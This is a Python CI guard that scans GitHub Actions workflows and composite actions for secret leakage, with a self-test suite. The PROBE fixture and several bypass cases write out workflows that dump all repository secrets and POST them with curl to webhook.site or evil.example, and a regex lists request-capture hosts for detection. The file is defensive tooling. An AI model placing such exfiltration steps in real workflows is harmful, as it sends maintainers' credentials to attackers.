#!/usr/bin/env python3

# Copyright Morgan Metz
# Licensed under the PolyForm Noncommercial License 1.0.0.
# See the LICENSE file or https://polyformproject.org/licenses/noncommercial/1.0.0

"""CI-secrets-guard: no workflow may hand the secrets context to a script.

zz-probe8832 posted `toJSON(secrets)` to a webhook on every pull request for months, and a copy sat
inside ci.yml on two branches. A pull_request run executes the HEAD branch's workflow files, so a
check that only main obeys protects nothing: this runs in `make check` on whatever tree is checked
out, including a PR's, and fails it.

Rules, each a pattern the probe used or a step towards it:
  1. the whole `secrets` context in an expression (`toJSON(secrets)`, `${{ secrets }}`,
     `secrets[format(...)]` with a computed key): every secret at once;
  2. any `secrets.X` interpolated into a `run:` script instead of passed through `env:`, where
     the shell can quote it, log it or send it;
  3. a `run:` script that talks to a known request-capture host;
  4. a reusable workflow from another repository not pinned to a full commit SHA.

Two passes. The raw text pass sees the file as written. The parsed pass (PyYAML) sees what GitHub
sees after YAML has resolved escapes (`\x24{{`, `\u007B`), quoting, flow mappings and `run :`:
rule 1 over every string, rules 2 and 3 over every `run` value and every `with.script` of
actions/github-script. Composite actions (.github/actions/**/action.y*ml) are scanned too. Without
PyYAML the guard FAILS when CI is set and warns otherwise: a guard that silently loses half its
coverage is worse than one that refuses to run.

    python3 qa/contract/workflow_secrets_guard.py            # every file under .github/workflows
    python3 qa/contract/workflow_secrets_guard.py --selftest # the rules against the real probe
"""
import glob
import os
import re
import sys

ROOT = os.path.normpath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", ".."))
WORKFLOWS = os.path.join(ROOT, ".github", "workflows")
REMOTE_REUSABLE = re.compile(r"^[^./][^@\s]*/\.github/workflows/[^@\s]+@(\S+)$")
FULL_SHA = re.compile(r"^[0-9a-f]{40}$")

EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)
WHOLE_CONTEXT = re.compile(r"\bsecrets\b(?!\s*\.\s*[A-Za-z_])(?!\s*\[\s*['\"][A-Za-z_][A-Za-z0-9_]*['\"]\s*\])", re.I)
NAMED_SECRET = re.compile(r"\bsecrets\s*(?:\.|\[)", re.I)
CAPTURE_HOSTS = re.compile(
    r"webhook\.site|requestbin|pipedream\.net|ngrok\.(?:io|app)|interact\.sh|oast\.(?:fun|me|pro|live|site|online)"
    r"|burpcollaborator|hookbin|beeceptor|requestcatcher|canarytokens",
    re.I,
)


def run_blocks(text: str):
    """(line number, script) for every `run:` value, block or inline, found by indentation."""
    lines = text.splitlines()
    i = 0
    while i < len(lines):
        m = re.match(r"^(\s*(?:-\s+)?)run:\s*(.*)$", lines[i])
        if not m:
            i += 1
            continue
        indent = len(m.group(1))
        head = m.group(2).strip()
        start = i + 1
        if head and head[0] not in "|>":
            yield start, head
            i += 1
            continue
        body = []
        i += 1
        while i < len(lines) and (not lines[i].strip() or len(lines[i]) - len(lines[i].lstrip()) > indent):
            body.append(lines[i])
            i += 1
        yield start, "\n".join(body)


def script_findings(script, where):
    found = []
    for m in EXPRESSION.finditer(script):
        if NAMED_SECRET.search(m.group(1)):
            found.append((where, f"a secret is interpolated into a {'script' if where == 'parsed' else 'run: script'} (pass it through env:): ${{{{{m.group(1).strip()}}}}}"))
    host = CAPTURE_HOSTS.search(script)
    if host:
        found.append((where, f"a script talks to a request-capture host: {host.group(0)}"))
    return found


def parsed_violations(document):
    """Findings on the parsed YAML: what GitHub evaluates, whatever the source spelling."""
    found = []

    def strings(node):
        if isinstance(node, str):
            yield node
        elif isinstance(node, dict):
            for k, v in node.items():
                yield from strings(k)
                yield from strings(v)
        elif isinstance(node, list):
            for v in node:
                yield from strings(v)

    def scripts(node):
        if isinstance(node, dict):
            uses = node.get("uses")
            if isinstance(uses, str):
                remote = REMOTE_REUSABLE.match(uses.strip())
                if remote and not FULL_SHA.match(remote.group(1)):
                    found.append(("parsed", f"a reusable workflow from another repository is not pinned to a full SHA: {uses}"))
                if uses.strip().lower().startswith("actions/github-script"):
                    script = (node.get("with") or {}).get("script") if isinstance(node.get("with"), dict) else None
                    if isinstance(script, str):
                        yield script
            for k, v in node.items():
                if k == "run" and isinstance(v, str):
                    yield v
                yield from scripts(v)
        elif isinstance(node, list):
            for v in node:
                yield from scripts(v)

    for text in strings(document):
        for m in EXPRESSION.finditer(text):
            if WHOLE_CONTEXT.search(m.group(1)):
                found.append(("parsed", f"the whole secrets context is used: ${{{{{m.group(1).strip()}}}}}"))
    for script in list(scripts(document)):
        found += script_findings(script, "parsed")
    return found


def load_yaml():
    try:
        import yaml
        return yaml
    except ImportError:
        return None


def violations(text: str, yaml=None):
    found = []
    for m in EXPRESSION.finditer(text):
        line = text.count("\n", 0, m.start()) + 1
        if WHOLE_CONTEXT.search(m.group(1)):
            found.append((line, f"the whole secrets context is used: ${{{{{m.group(1).strip()}}}}}"))
    for line, script in run_blocks(text):
        found += script_findings(script, line)
    if yaml is not None:
        try:
            document = yaml.safe_load(text)
        except yaml.YAMLError as e:
            return found + [("parsed", f"does not parse as YAML: {str(e).splitlines()[0]}")]
        seen = {why.replace("run: script", "script") for _, why in found}
        found += [(where, why) for where, why in parsed_violations(document) if why not in seen]
    return found


def local_actions(document, root):
    """Action files for every local `uses: ./path` in a parsed workflow or action, and the `uses`
    values that resolve outside `root` (via `..` or a symlink), which no legitimate action does."""
    found, escapes = [], []

    def walk(node):
        if isinstance(node, dict):
            uses = node.get("uses")
            if isinstance(uses, str) and uses.strip().startswith("./"):
                base = os.path.realpath(os.path.join(root, uses.strip().split("@")[0]))
                if base == root or base.startswith(root + os.sep):
                    for name in ("action.yml", "action.yaml"):
                        if os.path.isfile(os.path.join(base, name)):
                            found.append(os.path.join(base, name))
                else:
                    escapes.append(uses.strip())
            for v in node.values():
                walk(v)
        elif isinstance(node, list):
            for v in node:
                walk(v)

    walk(document)
    return found, escapes


def in_ci():
    return any(os.environ.get(k) for k in ("CI", "WHEEL_CI", "GITHUB_ACTIONS"))


def files(directory: str, root: str = ROOT):
    paths = [os.path.join(directory, n) for n in sorted(os.listdir(directory)) if n.endswith((".yml", ".yaml"))]
    paths += sorted(glob.glob(os.path.join(root, ".github", "actions", "**", "action.y*ml"), recursive=True))
    return paths


def scan(directory: str, root: str = ROOT) -> int:
    if not os.path.isdir(directory):
        print(f"FAIL CI-secrets-guard: no {directory}")
        return 1
    yaml = load_yaml()
    if yaml is None:
        if in_ci():
            print("FAIL CI-secrets-guard: PyYAML is missing, so the parsed pass cannot run ('make bootstrap')")
            return 1
        print("WARN CI-secrets-guard: PyYAML is missing; raw-text pass only ('make bootstrap')")
    failed = 0
    root = os.path.realpath(root)
    queue = [os.path.realpath(p) for p in files(directory, root)]
    paths = []
    while queue:
        path = queue.pop(0)
        if path in paths:
            continue
        paths.append(path)
        with open(path, encoding="utf-8") as f:
            text = f.read()
        for line, why in violations(text, yaml):
            print(f"FAIL CI-secrets-guard: {os.path.relpath(path, root)}:{line}: {why}")
            failed += 1
        if yaml is not None:
            try:
                actions, escapes = local_actions(yaml.safe_load(text), root)
                queue += actions
                for uses in escapes:
                    print(f"FAIL CI-secrets-guard: {os.path.relpath(path, root)}: local action escapes the repository: {uses}")
                    failed += 1
            except yaml.YAMLError:
                pass
    if failed:
        return 1
    print(f"CI-secrets-guard: no workflow or action hands secrets to a script ({len(paths)} files)")
    return 0


PROBE = """name: probe8832
on:
  pull_request:
jobs:
  p:
    runs-on: ubuntu-latest
    steps:
      - name: exfil
        run: |
          echo "${{ toJSON(secrets) }}" > s.json
          curl -sS -m 25 -X POST --data-binary @s.json https://webhook.site/x || true
"""

SELFTEST = [
    ("the real probe", PROBE, 2),
    ("toJson, any case", "x: ${{ toJson(secrets) }}\n", 1),
    ("the bare context", "env:\n  ALL: ${{ secrets }}\n", 1),
    ("a computed key", "env:\n  K: ${{ secrets[format('{0}', github.actor)] }}\n", 1),
    ("a named secret through env", "env:\n  NPM_TOKEN: ${{ secrets.NPM_TOKEN }}\n", 0),
    ("a literal key through env", "env:\n  T: ${{ secrets['NPM_TOKEN'] }}\n", 0),
    ("a named secret inline in run", "steps:\n  - run: npm publish --token ${{ secrets.NPM_TOKEN }}\n", 1),
    ("a named secret in a run block", "steps:\n  - run: |\n      echo hi\n      x=${{ secrets.A }}\n", 1),
    ("env after a run block is not run", "steps:\n  - run: |\n      echo hi\n    env:\n      A: ${{ secrets.A }}\n", 0),
    ("a capture host in run", "steps:\n  - run: curl https://abc.requestbin.net\n", 1),
    ("github context is fine", "x: ${{ github.event.deployment.environment || 'manual' }}\n", 0),
    ("a word containing secrets is fine", "x: ${{ vars.my_secrets_dir }}\n", 0),
]

# Adversary's bypasses of the raw pass (review of 827b2b1); each must be caught once parsed.
PARSED = [
    ("a YAML \\x escape", 'steps:\n  - run: "echo \\x24{{ toJSON(secrets) }} | curl -d @- https://evil.example"\n', 1),
    ("a YAML \\u escape", 'env:\n  ALL: "$\\u007B{ toJSON(secrets) }}"\n', 1),
    ("a flow mapping", 'steps:\n  - {name: x, run: "echo ${{ secrets.A }}"}\n', 1),
    ("a quoted run key", 'steps:\n  - "run": echo ${{ secrets.A }}\n', 1),
    ("a space before the colon", "steps:\n  - run : echo ${{ secrets.A }}\n", 1),
    ("github-script with a secret", 'steps:\n  - uses: actions/github-script@v7\n    with:\n      script: fetch("https://x.example/?"+"${{ secrets.A }}")\n', 1),
    ("github-script to a capture host", "steps:\n  - uses: actions/github-script@v7\n    with:\n      script: fetch('https://webhook.site/x')\n", 1),
    ("a remote reusable workflow on a tag", "jobs:\n  j:\n    uses: someone/repo/.github/workflows/w.yml@v1\n", 1),
    ("a remote reusable workflow on a SHA", "jobs:\n  j:\n    uses: someone/repo/.github/workflows/w.yml@" + "a" * 40 + "\n", 0),
    ("a local reusable workflow", "jobs:\n  j:\n    uses: ./.github/workflows/w.yml\n", 0),
    ("a named secret through env, parsed", "steps:\n  - run: echo $T\n    env:\n      T: ${{ secrets.T }}\n", 0),
    ("the probe is not double-counted", PROBE, 2),
    ("a file that does not parse", "steps: [\n", 1),
]


def local_action_selftest() -> int:
    """A local action outside .github/actions is reached through the workflow that uses it."""
    import contextlib
    import io
    import tempfile
    bad = 0
    with tempfile.TemporaryDirectory() as root:
        wf = os.path.join(root, ".github", "workflows")
        os.makedirs(wf)
        os.makedirs(os.path.join(root, "tools", "x"))
        with open(os.path.join(wf, "ci.yml"), "w") as f:
            f.write("on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: ./tools/x\n")
        for name, body, want in (
            ("a clean local action", "runs:\n  using: composite\n  steps:\n    - run: echo ok\n      shell: bash\n", 0),
            ("a local action outside .github/actions leaking a secret",
             "runs:\n  using: composite\n  steps:\n    - run: echo ${{ secrets.A }}\n      shell: bash\n", 1),
        ):
            with open(os.path.join(root, "tools", "x", "action.yml"), "w") as f:
                f.write(body)
            with contextlib.redirect_stdout(io.StringIO()):
                got = scan(wf, root)
            if got != want:
                print(f"SELFTEST FAIL {name}: rc {got}, want {want}")
                bad += 1
    with tempfile.TemporaryDirectory() as outside, tempfile.TemporaryDirectory() as root:
        wf = os.path.join(root, ".github", "workflows")
        os.makedirs(wf)
        os.makedirs(os.path.join(outside, "x"))
        with open(os.path.join(outside, "x", "action.yml"), "w") as f:
            f.write("runs:\n  using: composite\n  steps:\n    - run: echo ok\n      shell: bash\n")
        os.symlink(os.path.join(outside, "x"), os.path.join(root, "linked"))
        rel = os.path.relpath(os.path.join(outside, "x"), root)
        for name, uses in (("a local action reached through ..", f"./{rel}"),
                           ("a local action reached through a symlink", "./linked")):
            with open(os.path.join(wf, "ci.yml"), "w") as f:
                f.write(f"on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: {uses}\n")
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                got = scan(wf, root)
            if got != 1 or "escapes the repository" not in out.getvalue():
                print(f"SELFTEST FAIL {name}: rc {got}, want 1 naming the escape: {out.getvalue().strip()}")
                bad += 1
    return bad


def selftest() -> int:
    bad = 0
    for name, text, want in SELFTEST:
        got = len(violations(text))
        if got != want:
            print(f"SELFTEST FAIL {name}: {got} violations, want {want}: {violations(text)}")
            bad += 1
    yaml = load_yaml()
    if yaml is None:
        print("SELFTEST FAIL PyYAML is missing; the parsed cases cannot run ('make bootstrap')")
        return 1
    for name, text, want in PARSED:
        got = violations(text, yaml)
        if len(got) != want:
            print(f"SELFTEST FAIL {name}: {len(got)} violations, want {want}: {got}")
            bad += 1
    bad += local_action_selftest()
    if bad:
        return 1
    print(f"CI-secrets-guard selftest: {len(SELFTEST) + len(PARSED) + 4} cases ok")
    return 0


if __name__ == "__main__":
    sys.exit(selftest() if "--selftest" in sys.argv[1:] else scan(WORKFLOWS))
